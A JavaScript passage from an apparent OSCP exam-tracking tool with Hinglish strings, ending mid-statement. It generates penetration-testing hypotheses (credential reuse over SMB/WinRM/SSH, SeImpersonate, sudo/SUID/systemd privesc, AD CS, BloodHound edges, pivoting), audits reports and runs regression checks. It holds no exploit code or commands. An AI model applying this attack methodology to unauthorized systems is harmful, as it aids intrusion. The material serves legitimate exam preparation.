const v11WorkspaceBase=renderWorkspace;renderWorkspace=function(){v11WorkspaceBase();const t=activeTarget(),r=$('#workspaceExpertBar');if(t&&r){r.innerHTML=workspaceExpertHTML(t);$('#wsOpenExpert').onclick=()=>{switchView('workspaceView');}}};


/* Session backup includes expert preferences and coverage already lives in targets. */
const v11SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v11SessionBase(includeSecrets);o.app='OSCP-V13';o.version=11;o.expertPrefs=expertPrefs;return o};
const v11RestoreBase=restoreV9Payload;restoreV9Payload=function(o){expertPrefs=o?.expertPrefs||{rotation:30,break:120};v11RestoreBase(o);targets=targets.map(upgradeV11Target);safeStoreSet(STORE+'expertPrefs',JSON.stringify(expertPrefs));renderAllV11()};

function renderAllV11(){renderAllV10();renderDebt();}
const v11Switch=switchView;switchView=function(id){v11Switch(id);if(id==='debtView')renderDebt()};

/* ===== V12 Exam Closer: hypotheses / correlation / consistency ===== */
window.__OSCP_CORE_STAGE__='v12';
function upgradeV12Target(t){
 t=upgradeV11Target(t);
 t.hypothesisState=plainRecord(t.hypothesisState)?t.hypothesisState:{};
 const allowed=new Set(['queued','validating','proven','killed','parked']);for(const [k,v] of Object.entries(t.hypothesisState)){if(!allowed.has(v))delete t.hypothesisState[k]}
 return t;
}
targets=targets.map(upgradeV12Target);
const v12NewTargetBase=newTarget;
newTarget=function(){return upgradeV12Target(v12NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v11 → v12 legacy migration block was deleted —
   state-migration.js runs first and already migrates v11 state to v16. */

function portSet(t){return new Set((t?.ports||[]).filter(p=>p.state!=='closed').map(p=>+p.port))}
function successfulCredsFor(t,svc){
 return credentials.filter(c=>['valid','admin'].includes(c.checks?.[t.id+'|'+svc]));
}
function hypothesisTemplates(t){
 if(!t)return[];
 const ps=portSet(t),out=[],add=(id,rank,title,evidence,prereqs,kill,next,tag)=>out.push({id,rank,title,evidence,prereqs,kill,next,tag});
 const web=[80,443,8000,8080,8443].some(p=>ps.has(p));
 if(web){
  const miss=uncoveredServices(t).find(x=>x.name==='WEB')?.missing.map(x=>x.label)||[];
  add('web-foothold',2,'Web application → foothold',
      [`Web service exposed hai${t.host?': '+t.host:''}`, ...(hasSignal(t,'creds')?['Credential material maujood hai']:[])],
      miss.length?miss:['Ek concrete vulnerable input/auth/upload/config path pehchano'],
      'Minimum web coverage poori hai aur koi evidence dene wala clue nahi bacha.',
      miss[0]||'Sabse strong web clue pehle validate karo; saath-saath random fuzzing mat karo.',
      '[WEB:ENUM]');
 }
 if(ps.has(445)){
  const valid=successfulCredsFor(t,'SMB'),admin=valid.filter(c=>c.checks[t.id+'|SMB']==='admin');
  if(valid.length||hasSignal(t,'creds'))add('smb-access',admin.length?1:2,'SMB credential → useful authorization / lateral access',
      [valid.length?`${valid.length} credential(s) SMB par pehle se valid hain`:'Credential material maujood hai', ...(admin.length?['Admin-capable SMB state record ho chuki hai']:[])],
      admin.length?['Sabse kam disturbance wala, dobara chal sakne wala admin access path chuno']:['Credential × SMB test karo aur shares/admin authorization enumerate karo'],
      'Credentials ya to fail ho rahe hain, ya authenticate hokar bhi useful authorization nahi de rahe, aur koi share/file/session evidence nahi hai.',
      admin.length?'Evidence bank karo / admin-path ka saboot rakho, ya nayi identity se phir enumerate karo.':'Credential ko abhi SMB par validate karo.',
      '[CREDS:FANOUT]');
 }
 if(ps.has(5985)||ps.has(5986)){
  const v=successfulCredsFor(t,'WINRM');if(v.length||hasSignal(t,'creds'))add('winrm-shell',v.length?1:2,'Credential → stable WinRM shell',
    [v.length?`${v.length} credentials WinRM par validated hain`:'WinRM exposed hai + credential available hai'],
    v.length?['Stable shell lo aur turant Windows first-90-seconds chalao']:['Remote-management authorization validate karo'],
    'Known credentials kahin aur valid hain, lekin WinRM authorization baar-baar fail ho raha hai.',
    v.length?'Shell lo → local evidence → Windows privesc tree.':'Credential WinRM par test karo.',
    '[PORT:5985]');
 }
 if(ps.has(22)){
  const v=successfulCredsFor(t,'SSH');if(v.length||hasSignal(t,'creds'))add('ssh-shell',v.length?1:2,'Credential/key → SSH shell',
    [v.length?`${v.length} credentials SSH par validated hain`:'SSH exposed hai + credential material hai'],
    v.length?['Stable shell + local evidence + Linux first-90-seconds']:['Password/key/user SSH par validate karo'],
    'Saare mumkin credential/key candidates galat sabit ho gaye hain.',
    v.length?'Shell lekar local enumeration phir karo.':'Sabse best credential/key SSH par test karo.',
    '[PORT:22]');
 }
 if(hasSignal(t,'seimp'))add('seimp',1,'SeImpersonate → SYSTEM',
    ['SeImpersonate/SeAssignPrimaryToken signal mark hai'],
    ['Exact Windows build/context','Compatible service/RPC primitive','Ek harmless identity validation step'],
    'Privilege asli shell me enabled nahi hai, ya confirmed environment ke liye koi compatible primitive nahi hai.',
    'Compatible technique chunne se pehle build + service context confirm karo.',
    '[WIN:SEIMPERSONATE]');
 if(hasSignal(t,'sudo'))add('sudo',1,'sudo rule → root',
    ['sudo clue mark hai'],
    ['Exact sudo rule','Allowed arguments/environment','Controllable behavior/dependency'],
    'Allowed command ke sudo context me koi controllable execution/read/write primitive nahi hai.',
    'Exact sudo rule inspect karo aur ek controllable primitive prove karo.',
    '[LINUX:SUDO]');
 if(hasSignal(t,'suid'))add('suid',1,'Custom/unusual SUID → privileged dependency control',
    ['SUID/custom-binary clue mark hai'],
    ['Privileged execution behavior pehchano','Controllable PATH/library/config/temp/input dhoondho','Trigger'],
    'Tracing me koi attacker-controlled dependency nahi dikhti, ya binary controlled behavior se pehle effective privilege drop kar deta hai.',
    'file → strings → ldd/readelf → strace/ltrace; exact controlled dependency ka naam batao.',
    '[LINUX:SUID]');
 if(hasSignal(t,'systemd'))add('scheduled',1,'Cron/systemd → root execution',
    ['root scheduled/service clue mark hai'],
    ['Privileged actor','Writable executed dependency ya config','Known trigger/timing'],
    'Privileged unit/job indirectly writable nahi hai, ya use trigger nahi kiya ja sakta / wo apne aap trigger nahi hoga.',
    'Exact root-executed file/config pehchano aur write + trigger prove karo.',
    '[LINUX:SYSTEMD]');
 if(hasSignal(t,'bloodhound'))add('bh-edge',1,'BloodHound edge → controlled AD object/action',
    ['BloodHound edge mark hai'],
    ['Exact source principal','Exact target object','Permission semantics','Reachable/authenticated execution path'],
    'Manual ACL/permission check se graph edge galat sabit hota hai, ya zaroori action kiya hi nahi ja sakta.',
    'Koi object badalne se pehle exact edge manually validate karo.',
    '[AD:ACL]');
 if(hasSignal(t,'adcs'))add('adcs',1,'AD CS configuration → privilege path',
    ['AD CS clue mark hai'],
    ['Enabled template/CA','Effective enrollment/control rights','Zaroori EKU/mapping/config','Authentication outcome'],
    'Template/CA configuration ya effective rights is path ki prerequisites poori nahi karte.',
    'Targeted Certipy enumeration chalao aur kuch request/change karne se pehle ek exact vulnerable path prove karo.',
    '[AD:ADCS]');
 if(hasSignal(t,'internal'))add('pivot',1,'Internal route → nayi attack surface',
    ['Internal subnet/service signal mark hai'],
    ['Pivot host subnet tak pahunch sakta hai','Tunnel/session active hai','Sahi route','Target service route se reachable hai'],
    'Pivot host khud destination tak nahi pahunch sakta, ya route asal me hai hi nahi.',
    'Reachability prove karo: pivot → route/tunnel → ek internal host; phir us host ki fresh enumeration karo.',
    '[PIVOT:FLOW]');
 return out.sort((a,b)=>a.rank-b.rank);
}
function hypothesisState(t,id){return t.hypothesisState?.[id]||'queued'}
function hypBadge(st){return `<span class="hypStatus h-${st}">${esc(st.toUpperCase())}</span>`}

/* Correlation */
function subnet24(ip){const a=parseIPv4(ip);return a?`${a[0]}.${a[1]}.${a[2]}.0/24`:''}
function correlationData(){
 const sharedProducts=[],prodMap=new Map();
 targets.forEach(t=>(t.ports||[]).forEach(p=>{const key=[p.service,p.product,p.version].filter(Boolean).join(' ').trim();if(!key)return;const arr=prodMap.get(key)||[];arr.push({t,p});prodMap.set(key,arr)}));
 for(const [k,arr] of prodMap)if(arr.length>1)sharedProducts.push({k,arr});
 const subMap=new Map();targets.forEach(t=>{const s=subnet24(t.ip);if(s){const a=subMap.get(s)||[];a.push(t);subMap.set(s,a)}});const subnets=[...subMap].filter(([s,a])=>a.length>1);
 const credReuse=[];
 credentials.forEach(c=>{const hits=[];targets.forEach(t=>V7_SERVICES.forEach(s=>{const st=c.checks?.[t.id+'|'+s];if(st==='valid'||st==='admin')hits.push({t,s,st})}));if(hits.length>1)credReuse.push({c,hits})});
 const userMap=new Map();credentials.forEach(c=>{const u=(c.user||'').toLowerCase();if(!u)return;const a=userMap.get(u)||[];a.push(c);userMap.set(u,a)});const repeatedUsers=[...userMap].filter(([u,a])=>a.length>1);
 return {sharedProducts,subnets,credReuse,repeatedUsers};
}

/* Consistency / bankability */
function explicitKnownOtherIPs(text,t){
 const known=new Set(targets.filter(x=>x.id!==t.id).map(x=>x.ip).filter(Boolean)),found=[];
 for(const m of String(text||'').matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g))if(known.has(m[0]))found.push(m[0]);
 return [...new Set(found)];
}
function reportCorpus(t){
 return [t.report?.title,t.report?.foothold,t.report?.privesc,t.report?.commands,t.report?.screens,t.report?.remediation,(t.journal||[]).map(j=>j.command+' '+(j.note||'')).join('\n')].filter(Boolean).join('\n');
}
function consistencyAudit(t){
 const a=[],add=(p,title,why)=>a.push({p,title,why});
 if(!t)return a;
 const corpus=reportCorpus(t),other=explicitKnownOtherIPs(corpus,t),closure=closureItems(t),missingClosure=closure.filter(x=>!x.ok);
 if((+t.pointsAwarded||0)>0&&missingClosure.length)add(0,'Mile hue points poori tarah bank nahi hue',`${t.pointsAwarded} points record hain, lekin closure me abhi bhi ye missing hai: ${missingClosure.slice(0,5).map(x=>x.l).join('; ')}`);
 if(t.stage==='complete'&&missingClosure.length)add(0,'Target complete mark hai, lekin closure evidence missing hai',missingClosure.map(x=>x.l).join('; '));
 if(other.length)add(0,'Report/journal me dusre known target ka IP hai',`Audit me ${other.join(', ')} mila — target: ${t.ip||targetLabel(t)}. Check karo ki ye jaan-boojh kar pivot context hai, copy ki hui evidence nahi.`);
 if(!t.ip)add(0,'Target ka IP missing hai','Canonical target IP ke bina report/evidence packet mix-up ho sakta hai.');
 if(!t.report?.title)add(1,'Report title/finding khaali hai','Export se pehle foothold/vulnerability ka naam saaf likho.');
 if(!t.report?.commands)add(1,'Reproduction command section khaali hai','Sirf journal par bharosa mat karo; minimal reproducible chain report me rakho.');
 const placeholders=(corpus.match(/\b(?:TODO|TARGET|LHOST|LPORT|RHOST|PASSWORD|USERNAME|DC_IP)\b|<[^>\n]+>|\$[A-Z_]+/g)||[]);
 if(placeholders.length)add(1,'Report material me unresolved placeholder/TODO bacha hai',[...new Set(placeholders)].slice(0,12).join(', '));
 const proofItems=evidenceVault.filter(e=>e.targetId===t.id&&(e.kind==='proof'||e.kind==='local-proof'));
 if((t.status.local||t.status.foothold)&&!proofItems.some(e=>e.kind==='local-proof'))add(1,'Evidence Vault me koi local-proof file registered nahi hai','Local evidence file/screenshot register/hash karo taaki manifest closure state se match kare.');
 if((t.status.privesc||t.status.proof)&&!proofItems.some(e=>e.kind==='proof'))add(0,'Koi proof-class evidence file registered nahi hai','Root/SYSTEM record hai par Evidence Vault me koi proof-class entry nahi hai.');
 if(proofItems.some(e=>!e.ipVisible))add(1,'Proof-class evidence me target IP dikhna confirm nahi hai','Evidence Vault me proof/local-proof entries hain jinme IP dikhna confirm nahi hai.');
 if(proofItems.some(e=>!e.proofVisible))add(1,'Proof-class evidence me proof dikhna confirm nahi hai','Evidence Vault me proof/local-proof entries hain jinme proof dikhna confirm nahi hai.');
 if((t.journal||[]).length===0)add(2,'Command Journal khaali hai','Transcript/history import karo taaki report yaad ke bharose na rahe.');
 const cov=coverageStats(t);if(cov.total&&cov.pct<60&&t.stage!=='complete')add(2,'Service coverage abhi bhi kam hai',`Minimum service coverage: ${cov.pct}%. Agar strong validated path mil gaya hai to theek hai; warna kuch obvious enumeration abhi baki ho sakti hai.`);
 if(!a.length)add(9,'Consistency me koi problem nahi mili','Phir bhi screenshots, flag submissions, control-panel state aur official reporting requirements manually verify karo.');
 return a.sort((x,y)=>x.p-y.p);
}
function bankability(t){
 if(!t)return 0;let score=100;const issues=consistencyAudit(t);issues.forEach(x=>{if(x.p===0)score-=25;else if(x.p===1)score-=12;else if(x.p===2)score-=5});return Math.max(0,score);
}
function pointsAtRisk(){
 const total=targets.reduce((n,t)=>n+(+t.pointsAwarded||0),0),atRisk=targets.filter(t=>(+t.pointsAwarded||0)>0&&closureItems(t).some(x=>!x.ok)).reduce((n,t)=>n+(+t.pointsAwarded||0),0),completeRisk=targets.filter(t=>t.stage==='complete'&&consistencyAudit(t).some(x=>x.p===0)).length,unbanked=targets.filter(t=>(t.status.foothold||t.status.privesc)&&closureItems(t).some(x=>!x.ok)).length;
 return {total,atRisk,completeRisk,unbanked};
}

/* Operator enhancements */
function parkDecision(t){
 if(!t)return{go:false,title:'Koi target nahi',why:'Target add/select karo.'};
 const q=attentionQueue(t),p0=q.some(x=>x.p===0),high=(t.findings||[]).some(f=>f.confidence==='high')||hypothesisTemplates(t).some(h=>h.rank===1&&['queued','validating'].includes(hypothesisState(t,h.id)));
 const age=Math.floor((Date.now()-(t.lastActivity||Date.now()))/60000),rot=+expertPrefs.rotation||30;
 const exact=(t.next||[]).filter(Boolean).length>0;
 if(p0)return{go:false,title:'ABHI PARK MAT KARO',why:'Pehle evidence/points bank karo. P0 closure kaam bacha hai.'};
 if(high&&exact)return{go:false,title:'EK VALIDATION CHALTA RAKHO',why:'High-signal path hai aur agla action saaf hai. Pehle wo prerequisite validate karo, phir dobara socho.'};
 if(age>=rot&&!exact)return{go:true,title:'ROTATE / PARK KARO',why:`${age} minutes se koi state change record nahi hua, aur agla action bhi saaf likha nahi hai.`};
 if(!high&&uncoveredServices(t).length===0)return{go:true,title:'PARK KARNA THEEK HAI',why:'Koi high-signal path nahi bacha aur minimum imported-service coverage me koi obvious gap nahi hai.'};
 return{go:false,title:'METHOD SE CHALO',why:'Ya to coverage debt bacha hai, ya ek concrete hypothesis hai. Ek baar me ek hi action karo — jo evidence de.'};
}

/* Report audit summary */
const v12ReportBase=renderReport;renderReport=function(){v12ReportBase();};

/* Session state */
const v12SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v12SessionBase(includeSecrets);o.app='OSCP-V13';o.version=12;return o};
const v12RestoreBase=restoreV9Payload;restoreV9Payload=function(o){v12RestoreBase(o);targets=targets.map(upgradeV12Target);renderAllV12()};

function renderAllV12(){renderAllV11();}
const v12Switch=switchView;switchView=function(id){v12Switch(id);};

/* ===== V13 Battle-Tested: sanity / regression / freshness ===== */
window.__OSCP_CORE_STAGE__='v13';
const V13_RULE_DEFAULT='2026-09-23';
const V13_TOOL_SNAPSHOTS=[
 {name:'NetExec / nxc',verified:'2026-09-16',tag:'[CREDS:FANOUT]',maxDays:90},
 {name:'BloodHound CE',verified:'2026-09-16',tag:'[AD:BLOODHOUND]',maxDays:90},
 {name:'Impacket Kali wrappers',verified:'2026-09-16',tag:'[AD:KERBEROS]',maxDays:90},
 {name:'Certipy command family',verified:'2026-09-16',tag:'[AD:ADCS]',maxDays:60},
 {name:'Ligolo-ng v0.9.1 managed syntax',verified:'2026-09-16',tag:'[PIVOT:LIGOLO]',maxDays:60},
 /* R2-929: the tooling desk itself is a watchdog item, so its 3 Oct 2026
    review ages visibly instead of sitting as a stale line on the desk. */
 {name:'Tooling desk — Best Tools 2026 (penelope, RustHound-CE, smbclient-ng, RustScan)',verified:'2026-10-03',tag:'[TOOLING:2026]',maxDays:90}
];
let freshnessState=safeStoredRecord(STORE+'freshness',{rulesVerified:V13_RULE_DEFAULT});
let preExamState=safeStoredRecord(STORE+'preExam',{});
let regressionResults=[];

function upgradeV13Target(t){return upgradeV12Target(t)}
targets=targets.map(upgradeV13Target);

/* R2 #476 (3 Dec 2026): the v12 → v13 legacy migration block was deleted —
   state-migration.js runs first and already migrates v12 state to v16. */

/* Missed-edge detector */
function sanityIssues(t){
 const out=[],add=(p,title,why,action='',tag='')=>out.push({p,title,why,action,tag});
 if(!t)return out;
 const ps=portSet(t),dcLike=ps.has(53)&&ps.has(88)&&ps.has(389)&&ps.has(445),web=(t.ports||[]).some(p=>p.state!=='closed'&&canonicalServiceName(p)==='WEB');
 if(dcLike&&!['dc','ad-member'].includes(t.role))add(1,'Ports DC jaise hain, lekin role AD/DC nahi hai','53 + 88 + 389 + 445 AD/DC context saaf dikhate hain.','AD methodology par jao aur domain/DC/DNS/time verify karo.','[AD:FLOW]');
 if(web&&!hasSignal(t,'web'))add(2,'Web ports imported hain, lekin web surface signal missing hai','Workspace me exposed web surface kam dikh rahi hai.','Web signal mark karo aur minimum web coverage poori karo.','[WEB:ENUM]');
 if((ps.has(445)||ps.has(5985)||ps.has(3389)||ps.has(22))&&credentials.length&&credentialDebts().some(d=>d.t.id===t.id))add(1,'Credential material hai, lekin relevant services test nahi hui hain','Ek credential hai jo reachable service par test ho sakta hai, lekin uska validation result record nahi hai.','Credential Debt kholo aur sabse high-value test clear karo.','[CREDS:FANOUT]');
 if(t.status.privesc&&!t.status.proof)add(0,'PrivEsc/root state hai, lekin proof bank nahi hua','Technical objective achieve ho gaya hoga, lekin proof closure adhoora hai.','Attack roko aur proof submission/evidence abhi poora karo.','[EVIDENCE:PACKET]');
 if(t.status.local&&!t.status.foothold)add(1,'local.txt ki state hai, lekin foothold ki state nahi hai','State me contradiction hai; local proof mila hai to aam taur par foothold bhi hota hai.','Automation par bharosa karne se pehle workspace state theek karo.','[EVIDENCE:PACKET]');
 if(t.status.proof&&!t.status.privesc)add(1,'proof.txt ki state hai, lekin privesc ki state nahi hai','State model keh raha hai ki proof bina privileged access ke mil gaya.','Target state aur evidence ka relation theek karo.','[EVIDENCE:PACKET]');
 if((+t.pointsPossible||0)>0&&(+t.pointsAwarded||0)>(+t.pointsPossible||0))add(0,'Awarded points exceed possible points se zyada hain','Exam board ki state me hi gadbad hai.','Points-at-risk calculations use karne se pehle board theek karo.','');
 if((t.findings||[]).some(f=>f.confidence==='exploited')&&!(t.path||[]).some(p=>p.result==='success'))add(1,'Exploited finding ke liye koi successful attack-path step record nahi hai','Tumne exploitation record kiya, lekin wo path record nahi kiya jisse ye hua.','Context taaza hai, tabhi successful path step add karo.','');
 const proven=Object.entries(t.hypothesisState||{}).filter(([,v])=>v==='proven').map(([k])=>k);
 if(proven.length&&!((t.path||[]).some(p=>p.result==='success')||t.status.foothold||t.status.privesc))add(1,'Hypothesis proven mark hai, lekin access/path state change nahi hua','“Proven” ka matlab evidence, access, ya successful controlled primitive hona chahiye.','Jo path/evidence mila, wo record karo, ya hypothesis ki state downgrade karo.','');
 const validCred=credentials.some(c=>V7_SERVICES.some(s=>['valid','admin'].includes(c.checks?.[t.id+'|'+s])));
 if(validCred&&!hasSignal(t,'creds'))add(2,'Validated credential state hai, lekin credential signal missing hai','Signal nahi hai, isliye ho sakta hai decision engine credential reuse ko kam priority de.','Credential signal mark karo, phir debt queue dobara kholo.','[CREDS:FANOUT]');
 if(t.role==='dc'&&!dcLike)add(2,'Target DC marked hai par classic DC service cluster adhoora hai','Ye valid ho sakta hai, lekin verify karo ki role dusre target se copy nahi hua.','Asli host/domain evidence se domain role confirm karo.','[AD:FLOW]');
 if(t.stage==='complete'&&bankability(t)<90)add(0,'Target complete mark hai, lekin bankability kam hai',`Abhi bankability: ${bankability(t)}%.`,'Ise ginne se pehle Report Consistency kholo aur P0/P1 issues theek karo.','');
 if((t.ports||[]).length&&coverageStats(t).total&&coverageStats(t).pct===0)add(1,'Services imported hain, lekin koi minimum coverage detect nahi hui','Tumhare journal/state me minimum per-service checks me se ek bhi nahi dikh raha.','Aage exploitation se pehle sirf bache hue minimum checks chalao.','');
 if((t.path||[]).some(p=>p.type==='lateral'&&p.result==='success')&&!hasSignal(t,'internal'))add(2,'Successful lateral/pivot path hai, lekin internal-network signal nahi hai','Ho sakta hai decision engine nayi attack surface ko priority na de.','Internal/pivot signal mark karo aur naya host/network phir enumerate karo.','[PIVOT:FLOW]');
 if(!out.length)add(9,'Koi contradiction nahi mili','Ye sirf ek sanity check hai — isse ye sabit nahi hota ki enumeration ya reasoning poori hai.','','');
 return out.sort((a,b)=>a.p-b.p);
}

/* Freshness */
function utcDay(s){const d=new Date(s+'T00:00:00Z');return Number.isNaN(+d)?null:d}
function ageDays(s){const d=utcDay(s);return d?Math.max(0,Math.floor((Date.now()-d.getTime())/86400000)):99999}
function freshnessLevel(age,max){return age<=Math.floor(max/2)?'good':age<=max?'warn':'bad'}
function freshnessHTML(name,verified,max,detail=''){
 const age=ageDays(verified),level=freshnessLevel(age,max),pct=Math.min(100,age/max*100);
 return `<div class="freshItem"><div class="row" style="justify-content:space-between"><b>${esc(name)}</b><span class="guardStatus ${level==='good'?'ok':level==='warn'?'warn':'bad'}">${age}d purana</span></div><div class="tiny">Verified ${esc(verified)} · warning threshold ${max} din${detail?' · '+esc(detail):''}</div><div class="freshBar" style="margin-top:7px"><div class="fresh${level[0].toUpperCase()+level.slice(1)}" style="width:${pct}%"></div></div></div>`;
}
const PRE_EXAM_ITEMS=[
 ['rules','Official OffSec Exam Guide/FAQ haal hi me dobara check kiya hai'],
 ['validator','Built-in functional self-tests aur methodology regressions pass hue'],
 ['preflight','Kali tool preflight import/review kiya'],
 ['scope','Scope allowlist configured hai'],
 ['lhost','Sahi VPN/LHOST configured hai'],
 ['backup','Session backup export karke test-restore kiya'],
 ['browser','Console proctored exam host par offline khula'],
 ['devices','Phone/tablet/dusre electronic devices hataye / door rakhe hain; koi extra unshared monitor/TV nahi hai'],
 ['proof','Proof/screenshot closure requirements review kiye'],
 ['clock','System clock/timezone sahi hai'],
 ['quickcard','Simple Exam / Decision Desk offline khul jata hai aur searchable hai']
];

/* Real-engine regression harness */
const REGRESSION_CASES=[
 {name:'Root mila, lekin proof bank nahi hua',expect:'attention:Proof evidence abhi bank karo',target:{ip:'10.0.0.1',role:'linux',stage:'evidence',status:{tcp:true,foothold:true,privesc:true,proof:false},signals:['linux-shell'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'attention',contains:'Proof evidence abhi bank karo'},
 {name:'Linux sudo clue se rank-1 hypothesis banti hai',expect:'hypothesis:[LINUX:SUDO]',target:{ip:'10.0.0.2',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','sudo'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'hyp',contains:'[LINUX:SUDO]'},
 {name:'Custom SUID se rank-1 hypothesis banti hai',expect:'hypothesis:[LINUX:SUID]',target:{ip:'10.0.0.3',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','suid'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'hyp',contains:'[LINUX:SUID]'},
 {name:'SeImpersonate se rank-1 hypothesis banti hai',expect:'hypothesis:[WIN:SEIMPERSONATE]',target:{ip:'10.0.0.4',role:'windows',status:{tcp:true,foothold:true},signals:['windows-shell','seimp'],ports:[{port:5985,proto:'tcp',state:'open',service:'wsman'}]},check:'hyp',contains:'[WIN:SEIMPERSONATE]'},
 {name:'Galat role wale DC-like ports pakde jate hain',expect:'sanity:DC-like service cluster',target:{ip:'10.0.0.5',role:'windows',status:{tcp:true},signals:[],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'sanity',contains:'DC-like service cluster'},
 {name:'Bina web signal wala web port pakda jata hai',expect:'sanity:Web ports imported',target:{ip:'10.0.0.6',role:'unknown',status:{tcp:true},signals:[],ports:[{port:80,proto:'tcp',state:'open',service:'http'}]},check:'sanity',contains:'Web ports imported'},
 {name:'Missing closure wala complete target P0 hai',expect:'audit:marked complete',target:{ip:'10.0.0.7',role:'linux',stage:'complete',status:{tcp:true,foothold:true,privesc:true},signals:['linux-shell'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'audit',contains:'marked complete'},
 {name:'Possible se zyada points pakde jate hain',expect:'sanity:Awarded points exceed possible',target:{ip:'10.0.0.8',role:'unknown',pointsPossible:10,pointsAwarded:20,status:{tcp:true},signals:[],ports:[]},check:'sanity',contains:'Awarded points exceed possible'},
 {name:'Bina access wali proven hypothesis pakdi jati hai',expect:'sanity:Hypothesis marked proven',target:{ip:'10.0.0.9',role:'linux',status:{tcp:true},signals:['sudo'],hypothesisState:{sudo:'proven'},ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'sanity',contains:'Hypothesis marked proven'},
 {name:'Internal signal se pivot hypothesis banti hai',expect:'hypothesis:[PIVOT:FLOW]',target:{ip:'10.0.0.10',role:'pivot',status:{tcp:true,foothold:true},signals:['internal'],ports:[]},check:'hyp',contains:'[PIVOT:FLOW]'},
 {name:'BloodHound signal se ACL hypothesis banti hai',expect:'hypothesis:[AD:ACL]',target:{ip:'10.0.0.11',role:'dc',status:{tcp:true},signals:['bloodhound'],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'hyp',contains:'[AD:ACL]'},
 {name:'AD CS signal se ADCS hypothesis banti hai',expect:'hypothesis:[AD:ADCS]',target:{ip:'10.0.0.12',role:'dc',status:{tcp:true},signals:['adcs'],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'hyp',contains:'[AD:ADCS]'},
 {name:'P0 ke saath root park nahi hota',expect:'park:DO NOT PARK',target:{ip:'10.0.0.13',role:'windows',status:{tcp:true,foothold:true,privesc:true,proof:false},signals:['windows-shell'],ports:[{port:5985,proto:'tcp',state:'open',service:'wsman'}]},check:'park',contains:'DO NOT PARK'},
 {name:'Kam imported coverage audit me dikhti hai',expect:'audit:coverage abhi bhi kam hai',target:{ip:'10.0.0.14',role:'web',status:{tcp:true},signals:['web'],ports:[{port:80,proto:'tcp',state:'open',service:'http'},{port:22,proto:'tcp',state:'open',service:'ssh'}],journal:[]},check:'audit',contains:'coverage abhi bhi kam hai'},
 {name:'Bina foothold wali local state contradiction hai',expect:'sanity:local.txt state exists',target:{ip:'10.0.0.15',role:'linux',status:{tcp:true,local:true,foothold:false},signals:[],ports:[]},check:'sanity',contains:'local.txt state exists'},
 {name:'Bina privesc wali proof state contradiction hai',expect:'sanity:proof.txt state exists',target:{ip:'10.0.0.16',role:'windows',status:{tcp:true,proof:true,privesc:false},signals:[],ports:[]},check:'sanity',contains:'proof.txt state exists'},
 {name:'Bina path wali exploited finding pakdi jati hai',expect:'sanity:Exploited finding has no successful',target:{ip:'10.0.0.17',role:'linux',status:{tcp:true},signals:[],findings:[{title:'x',confidence:'exploited'}],ports:[]},check:'sanity',contains:'Exploited finding has no successful'},
 {name:'Scheduled Linux signal se systemd hypothesis banti hai',expect:'hypothesis:[LINUX:SYSTEMD]',target:{ip:'10.0.0.18',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','systemd'],ports:[]},check:'hyp',contains:'[LINUX:SYSTEMD]'}
];
function regressionTarget(raw){
 const t=upgradeV13Target({id:'reg-'+Math.random(),host:'',notes:'',next:['','',''],findings:[],path:[],evidence:{},report:{title:'',foothold:'',privesc:'',commands:'',screens:'',remediation:''},journal:[],hypothesisState:{},pointsPossible:0,pointsAwarded:0,...raw});
 t.status={...(raw.status||{})};t.signals=[...(raw.signals||[])];t.ports=[...(raw.ports||[])];t.findings=[...(raw.findings||[])];t.path=[...(raw.path||[])];t.journal=[...(raw.journal||[])];t.hypothesisState={...(raw.hypothesisState||{})};return t;
}
function evaluateRegression(tc){
 const saved={targets,credentials,evidenceVault,activeTargetId};
 try{
  const t=regressionTarget(tc.target);targets=[t];credentials=[];evidenceVault=[];activeTargetId=t.id;
  let observed='';
  if(tc.check==='hyp')observed=hypothesisTemplates(t).map(x=>x.tag+' '+x.title).join(' | ');
  else if(tc.check==='audit')observed=consistencyAudit(t).map(x=>x.title).join(' | ');
  else if(tc.check==='sanity')observed=sanityIssues(t).map(x=>x.title).join(' | ');
  else if(tc.check==='park')observed=parkDecision(t).title+' '+parkDecision(t).why;
  else if(tc.check==='attention')observed=attentionQueue(t).map(x=>x.title).join(' | ');
  const pass=observed.toLowerCase().includes(tc.contains.toLowerCase());return {pass,observed};
 }finally{targets=saved.targets;credentials=saved.credentials;evidenceVault=saved.evidenceVault;activeTargetId=saved.activeTargetId}
}
function runRegressionSuite(){
 regressionResults=REGRESSION_CASES.map((tc,i)=>({...tc,...evaluateRegression(tc),i:i+1}));
}

/* Operator integrations */


/* Session payload */
const v13SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v13SessionBase(includeSecrets);o.app='OSCP-V13';o.version=13;o.freshnessState=freshnessState;o.preExamState=preExamState;return o};
const v13RestoreBase=restoreV9Payload;restoreV9Payload=function(o){freshnessState=o?.freshnessState||{rulesVerified:V13_RULE_DEFAULT};preExamState=o?.preExamState||{};v13RestoreBase(o);targets=targets.map(upgradeV13Target);safeStoreSet(STORE+'freshness',JSON.stringify(freshnessState));safeStoreSet(STORE+'preExam',JSON.stringify(preExamState));renderAllV13()};

function renderAllV13(){renderAllV12();}
const v13Switch=switchView;switchView=function(id){v13Switch(id);};

/* ===== V14 Exam-Hardened Layer ===== */
window.__OSCP_CORE_STAGE__='v14';
let examClock=safeStoredRecord(STORE+'examClock',{start:''});
let revertState=safeStoredRecord(STORE+'revertState',{bankUsed:0,resetUsed:false,ledger:[]});
function normalizeRevertState(v){v=plainRecord(v)?v:{};return{...v,bankUsed:Number.isFinite(+v.bankUsed)?Math.min(24,Math.max(0,+v.bankUsed)):0,resetUsed:!!v.resetUsed,ledger:Array.isArray(v.ledger)?v.ledger.filter(plainRecord):[]}}
revertState=normalizeRevertState(revertState);
let submissionState=safeStoredRecord(STORE+'submissionState',{});

const V16_TOOL_REF=[
